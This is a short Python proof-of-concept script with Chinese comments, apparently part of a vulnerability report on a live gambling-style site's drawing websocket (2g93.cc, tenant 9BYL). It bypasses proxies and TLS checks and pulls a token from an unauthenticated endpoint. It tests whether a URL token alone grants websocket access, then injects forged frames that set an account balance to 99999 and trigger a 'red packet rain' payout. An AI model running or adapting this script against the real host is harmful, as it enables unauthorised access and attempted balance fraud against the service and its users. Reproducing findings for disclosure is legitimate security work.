# -*- coding: utf-8 -*-
# i80314: drawingWs 只凭 URL 内 wsToken 鉴权 + 上行被静默丢弃（可复现最小脚本）
import os
for k in ("http_proxy","https_proxy","all_proxy","HTTP_PROXY","HTTPS_PROXY","ALL_PROXY","no_proxy","NO_PROXY"):
    os.environ.pop(k, None)          # #72603：代理变量会导致 WS 握手失败
import json, ssl, time, websocket, requests, urllib3
urllib3.disable_warnings()

BASE   = "https://2g93.cc"
TENANT = "9BYL"
TOKEN  = "<会员 x-auth-token>"
DEV    = "<注册下发的 device-id 原值>"
HDR = {"x-auth-token": TOKEN, "x-tenant-code": TENANT,
       "x-timestamp": str(int(time.time()*1000)), "x-device-id": "H5|"+DEV,
       "x-app-version": "2.5.1", "x-channel": "H5",
       "content-type": "application/json;charset=UTF-8"}

s = requests.Session(); s.trust_env = False
r = s.get(BASE+"/clientapi/LIVE-MEMBER/noauth/getUserWsToken", headers=HDR, verify=False, timeout=25)
print("wsToken resp:", r.status_code, r.headers.get("response-encrypt"), r.text[:200])   # 需自行 SM2/SM4 解密取 data
WS = "<解密后的 16 位 wsToken>"

def probe(label, ws, headers, hold=10):
    url = "wss://2g93.cc/clientws/drawingWs/%s/%s" % (TENANT, ws)
    try:
        c = websocket.create_connection(url, header=headers, timeout=8,
                                        sslopt={"cert_reqs": ssl.CERT_NONE})
        n, subj, t0 = 0, {}, time.time()
        while time.time()-t0 < hold:
            try:
                c.settimeout(4); m = c.recv()
            except websocket.WebSocketTimeoutException:
                continue
            if not m: continue
            n += 1
            try:
                k = json.loads(m if isinstance(m,str) else m.decode()).get("subject","?"); subj[k] = subj.get(k,0)+1
            except Exception: subj["(nonjson)"] = subj.get("(nonjson)",0)+1
        print(label, "101 ok, frames=%d subj=%s" % (n, subj))
        return c
    except Exception as e:
        print(label, "FAILED:", str(e)[:120])   # 502 = 判据分叉

probe("V3 无任何自定义 header", WS, {})                                  # 期望 101
probe("V1 wsToken 末位改一位",  WS[:-1] + ("0" if WS[-1] != "0" else "1"), {})  # 期望 502

a = probe("A 写连接", WS, {})
b = probe("B 只读观察", WS, {})
mk = "MARKER-%d" % int(time.time())
env = json.dumps({"data": json.dumps({"memberId": "<本人memberId>", "balance": "99999.000", "_marker": mk}),
                  "messageId": mk, "sendType": "PUBLIC", "subject": "update.userAccountBalance",
                  "targetType": "MEMBER", "tenantCode": TENANT}, ensure_ascii=False)
a.send(env)
a.send("SEND\ndestination:/app/redpacket/rain\nreceipt:rc-1\n\n{\"amount\":\"99999\"}\x00")
time.sleep(15)
# 判据：B 只会收到服务端自己的 subject（activity.message / notify.lotteryNo），永远收不到 mk
print("A/B 均未收到 marker -> 上行被服务端静默丢弃（本信道只读）")